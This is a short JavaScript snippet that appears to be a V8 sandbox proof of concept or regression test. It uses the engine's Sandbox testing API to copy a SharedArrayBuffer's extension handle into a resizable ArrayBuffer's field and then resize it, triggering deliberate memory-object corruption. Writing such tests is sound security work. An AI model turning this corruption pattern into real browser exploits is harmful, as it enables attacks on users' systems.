const rab = new ArrayBuffer(0x1000, { maxByteLength: 0x100000 });
const sab = new SharedArrayBuffer(0x10000);

const extOffset = Sandbox.getFieldOffset(
    Sandbox.getInstanceTypeIdOf(rab), 'extension');
const sabExtHandle = Sandbox.readObjectField(sab, extOffset, 32);

Sandbox.corruptObjectField(rab, extOffset, sabExtHandle, 32);
rab.resize(0x1000);
